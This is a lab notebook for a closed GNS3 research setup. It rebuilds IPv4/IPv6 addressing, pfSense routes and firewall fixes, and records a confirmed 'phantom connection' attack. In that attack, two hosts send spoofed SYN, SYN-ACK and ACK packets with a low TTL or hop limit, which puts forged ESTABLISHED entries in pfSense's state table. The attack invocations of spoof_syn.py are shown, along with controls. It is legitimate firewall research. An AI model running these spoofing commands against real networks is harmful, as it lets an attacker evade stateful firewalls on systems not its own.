# Phantom Lab — Setup & Verification Commands

Status: **IPv4 attack confirmed working** (ESTABLISHED:ESTABLISHED at TTL=3, TIME_WAIT:TIME_WAIT at TTL=64). **IPv6 attack confirmed working** (same pattern, HLIM=3 vs HLIM=64). Full topology/background/research write-up lives in `Claude.md` — this file is the command reference for rebuilding node state after a restart and for re-running the experiments.

---

## Addressing plan

### IPv4

| Segment | Subnet | Addresses |
|---|---|---|
| ClientLAN (LAN side) | `192.168.10.0/24` | Client `.10`, AttackerA `.20`, RouterA `.1` |
| RouterA ↔ pfSense LAN link | `192.168.20.0/30` | RouterA `.1`, pfSense LAN `.2` |
| pfSense WAN ↔ RouterB link | `10.0.1.0/30` | pfSense WAN `.1`, RouterB `.2` |
| ServerLAN (WAN side) | `10.0.2.0/24` | RouterB `.1`, Server `.10`, AttackerB `.20` |

### IPv6

| Segment | Prefix | Addresses |
|---|---|---|
| ClientLAN (LAN side) | `fd00:10::/64` | Client `::10`, AttackerA `::20`, RouterA `::1` |
| RouterA ↔ pfSense LAN link | `fd00:20::/64` | RouterA `::1`, pfSense LAN `::2` |
| pfSense WAN ↔ RouterB link | `fd01:1::/64` | pfSense WAN `::1`, RouterB `::2` |
| ServerLAN (WAN side) | `fd01:2::/64` | RouterB `::1`, Server `::10`, AttackerB `::20` |

**Note:** point-to-point links use `/64` for both protocols (not `/30`/`/127`) on the IPv6 side specifically — a `/127` was tried first but `::1`/`::2` straddle a subnet boundary under `/127` math (valid pairs are `::0`/`::1`, `::2`/`::3`, not `::1`/`::2`), which caused `RTNETLINK answers: No route to host` when adding the RouterA route. `/64` sidesteps this.

**Reminder:** `lab-toolbox` nodes lose all IP/route config on every container restart (no persistent network config daemon) — all of the `ip addr`/`ip route` commands below need to be re-run after any Stop (not Suspend) of a node.

---

## IPv4 experiment

### Node configuration

```bash
# Client (SwitchA segment, with AttackerA and RouterA)
ip addr add 192.168.10.10/24 dev eth0
ip route add default via 192.168.10.1

# AttackerA (SwitchA segment, alongside Client)
ip addr add 192.168.10.20/24 dev eth0
ip route add default via 192.168.10.1

# RouterA (ClientLAN-facing + pfSense-LAN-facing — confirm which physical
# interface is which for your actual GNS3 wiring before assuming eth0/eth1)
ip addr add 192.168.10.1/24 dev eth0    # ClientLAN side
ip addr add 192.168.20.1/30 dev eth1    # link to pfSense LAN
sysctl -w net.ipv4.ip_forward=1
ip route add 10.0.2.0/24 via 192.168.20.2   # ServerLAN via pfSense LAN

# RouterB (pfSense-WAN-facing + ServerLAN-facing — confirm wiring, same caveat)
ip addr add 10.0.1.2/30 dev eth0        # link to pfSense WAN
ip addr add 10.0.2.1/24 dev eth1        # ServerLAN side
sysctl -w net.ipv4.ip_forward=1
ip route add 192.168.10.0/24 via 10.0.1.1   # ClientLAN via pfSense WAN

# Server (SwitchB segment, with AttackerB and RouterB)
ip addr add 10.0.2.10/24 dev eth0
ip route add default via 10.0.2.1

# AttackerB (SwitchB segment, alongside Server)
ip addr add 10.0.2.20/24 dev eth0
ip route add default via 10.0.2.1
```

### pfSense configuration

```
Interfaces:
  LAN eth1: 192.168.20.2/30
  WAN eth0: 10.0.1.1/30
```

```bash
# Static routes (shell — kernel-level, does NOT survive reboot;
# use System > Routing > Gateways + Static Routes in the GUI for persistence)
route add -net 192.168.10.0/24 192.168.20.1   # to ClientLAN via RouterA
route add -net 10.0.2.0/24 10.0.1.2           # to ServerLAN via RouterB
```

**Firewall rule fix (hit during build):** default LAN "allow" rule's source alias (`LAN net`) only matches pfSense's own directly-connected `192.168.20.0/30`, not the routed `192.168.10.0/24` ClientLAN one hop out via RouterA. Fix: set the rule's **Source** to `any` (simplest for a closed lab).

**Outbound NAT:** set to **disabled** mode (not the Automatic default) so source IPs aren't rewritten — would break the spoofing premise otherwise. Confirmed via `pfctl -s nat` showing no active `nat on ...` line.

### Verification

```bash
# On each Docker node after configuring:
ip a
ip r
cat /proc/sys/net/ipv4/ip_forward   # confirm forwarding is on (RouterA/RouterB only)

# On pfSense:
netstat -rn
pfctl -s nat      # confirm no active NAT translation
pfctl -s state    # watch state table during tests
pfctl -st         # state timeouts settings (-s timeouts)

# Watch for blocked traffic while testing:
tail -f /var/log/filter.log

# Real end-to-end connectivity test (do this BEFORE the spoofing test):
# Server:
nc -l 4444
# Client:
nc 10.0.2.10 4444
# → confirm pfctl -s state shows both-direction ESTABLISHED with real IPs
```

### Attack commands

```bash
# AttackerA — spoof Client's SYN
python3 spoof_syn.py --src 192.168.10.10 --dst 10.0.2.10 \
    --sport 51000 --dport 4444 --ttl 3 --flags S --seq 1000

# AttackerB — spoof Server's SYN-ACK
python3 spoof_syn.py --src 10.0.2.10 --dst 192.168.10.10 \
    --sport 4444 --dport 51000 --ttl 3 --flags SA --seq 2000 --ack 1001

# AttackerA — spoof the closing ACK
python3 spoof_syn.py --src 192.168.10.10 --dst 10.0.2.10 \
    --sport 51000 --dport 4444 --ttl 3 --flags A --seq 1001 --ack 2001
```

Expect `pfctl -s state`: `SYN_SENT:CLOSED` → `ESTABLISHED:SYN_SENT` → `ESTABLISHED:ESTABLISHED`.

### Negative control

Before running: put a real listener on Server (`nc -l 4444`) so the real Server's genuine reply to the now-reaching spoofed SYN is a real SYN-ACK, not a confounding closed-port RST.

Same 3 commands, `--ttl 64` instead of `--ttl 3`. Expect `pfctl -s state`: `TIME_WAIT:TIME_WAIT` almost immediately (real Client gets an unsolicited SYN-ACK it never requested and fires a real RST).

---

## IPv6 experiment

### Node configuration

```bash
# Client
ip -6 addr add fd00:10::10/64 dev eth0
ip -6 route add default via fd00:10::1

# AttackerA
ip -6 addr add fd00:10::20/64 dev eth0
ip -6 route add default via fd00:10::1

# RouterA (confirm actual eth-to-link mapping before assuming — see IPv4 note above)
ip -6 addr add fd00:10::1/64 dev eth0
ip -6 addr add fd00:20::1/64 dev eth1
sysctl -w net.ipv6.conf.all.forwarding=1
ip -6 route add fd01:2::/64 via fd00:20::2   # ServerLAN via pfSense LAN

# RouterB — eth0 is the pfSense-facing interface on this build (confirmed by
# physical wiring check), eth1 is ServerLAN-facing
ip -6 addr add fd01:1::2/64 dev eth0   # link to pfSense WAN
ip -6 addr add fd01:2::1/64 dev eth1   # ServerLAN
sysctl -w net.ipv6.conf.all.forwarding=1
ip -6 route add fd00:10::/64 via fd01:1::1   # ClientLAN via pfSense WAN

# Server
ip -6 addr add fd01:2::10/64 dev eth0
ip -6 route add default via fd01:2::1

# AttackerB
ip -6 addr add fd01:2::20/64 dev eth0
ip -6 route add default via fd01:2::1
```

### pfSense configuration

```
Interfaces:
  LAN: Static IPv6, fd00:20::2/64
  WAN: Static IPv6, fd01:1::1/64
```

```bash
# Static routes (shell — same non-persistence caveat as IPv4)
route add -inet6 fd00:10::/64 fd00:20::1   # to ClientLAN via RouterA
route add -inet6 fd01:2::/64 fd01:1::2     # to ServerLAN via RouterB
```

**Firewall rule fix (same class of bug as IPv4, plus one more wrinkle):** the LAN allow rule was still **IPv4-only** in its Address Family setting — pfSense's auto-generated default rule doesn't cover IPv6 at all until changed. Fixed by setting the rule's Address Family to **IPv4+IPv6** (or adding a parallel IPv6 rule) with Source `any`, same routed-subnet reasoning as the IPv4 fix.

**NAT:** no NAT66/NPt configured — confirm `pfctl -s nat` shows nothing IPv6-related, same spirit as the IPv4 NAT check.

### Editing `config.xml` directly (used for the firewall-rule fix above)

```bash
xmllint --noout /cf/conf/config.xml   # validate syntax before reloading
cp /cf/conf/config.xml /cf/conf/config.xml.bak   # backup first
# edit with vi, save
rm /tmp/config.cache   # REQUIRED — filter_configure() reads the stale cache
                       # otherwise, even after editing config.xml on disk
/etc/rc.filter_configure
```

If a broader reload is ever needed (interface/routing changes, not just filter rules): `/etc/rc.reload_all` instead of `rc.filter_configure` — reparses everything, not just the packet filter.

### Verification

```bash
# On each Docker node:
ip -6 addr show
ip -6 route show
ip -6 route get fd01:2::10   # confirm actual route resolution for a specific target
ip -6 neigh show             # confirm NDP resolved (REACHABLE/STALE, not FAILED)

# On pfSense:
netstat -rn -f inet6
route -6 get fd00:10::10
route -6 get fd01:2::10
pfctl -s rules | grep -i inet6   # confirm the IPv6 firewall rule actually loaded
pfctl -s state

# Watch for blocked traffic while testing:
tail -f /var/log/filter.log

# Real end-to-end connectivity test (before the spoofing test):
# Server:
nc -6 -l 4444
# Client:
nc -6 fd01:2::10 4444
# → confirm pfctl -s state shows both-direction ESTABLISHED with real v6 addrs
```

(`nc` flag syntax varies by build — `netcat-openbsd` uses `-6 -l 4444`; traditional/GNU netcat may need `-6 -l -p 4444`; `ncat` uses the same `-6 -l 4444` form. Check `nc -h` on the actual container if a variant errors.)

### Attack commands

```bash
# AttackerA — spoof Client's SYN
python3 spoof_syn.py --v6 --src fd00:10::10 --dst fd01:2::10 \
    --sport 51000 --dport 4444 --hlim 3 --flags S --seq 1000

# AttackerB — spoof Server's SYN-ACK
python3 spoof_syn.py --v6 --src fd01:2::10 --dst fd00:10::10 \
    --sport 4444 --dport 51000 --hlim 3 --flags SA --seq 2000 --ack 1001

# AttackerA — spoof the closing ACK
python3 spoof_syn.py --v6 --src fd00:10::10 --dst fd01:2::10 \
    --sport 51000 --dport 4444 --hlim 3 --flags A --seq 1001 --ack 2001
```

Confirmed: `pfctl -s state` shows the phantom connection reach `ESTABLISHED:ESTABLISHED`.

### Negative control

Same listener note as IPv4 — have `nc -6 -l 4444` running on Server first, so the real Server's reply to the now-reaching spoofed SYN is a genuine SYN-ACK rather than a confounding closed-port RST.

Same 3 commands, `--hlim 64` instead of `--hlim 3`.

Confirmed: `pfctl -s state` shows `TIME_WAIT:TIME_WAIT` (real Client gets an unsolicited SYN-ACK and fires a real RST), in contrast to the clean `ESTABLISHED:ESTABLISHED` path at HLIM=3.
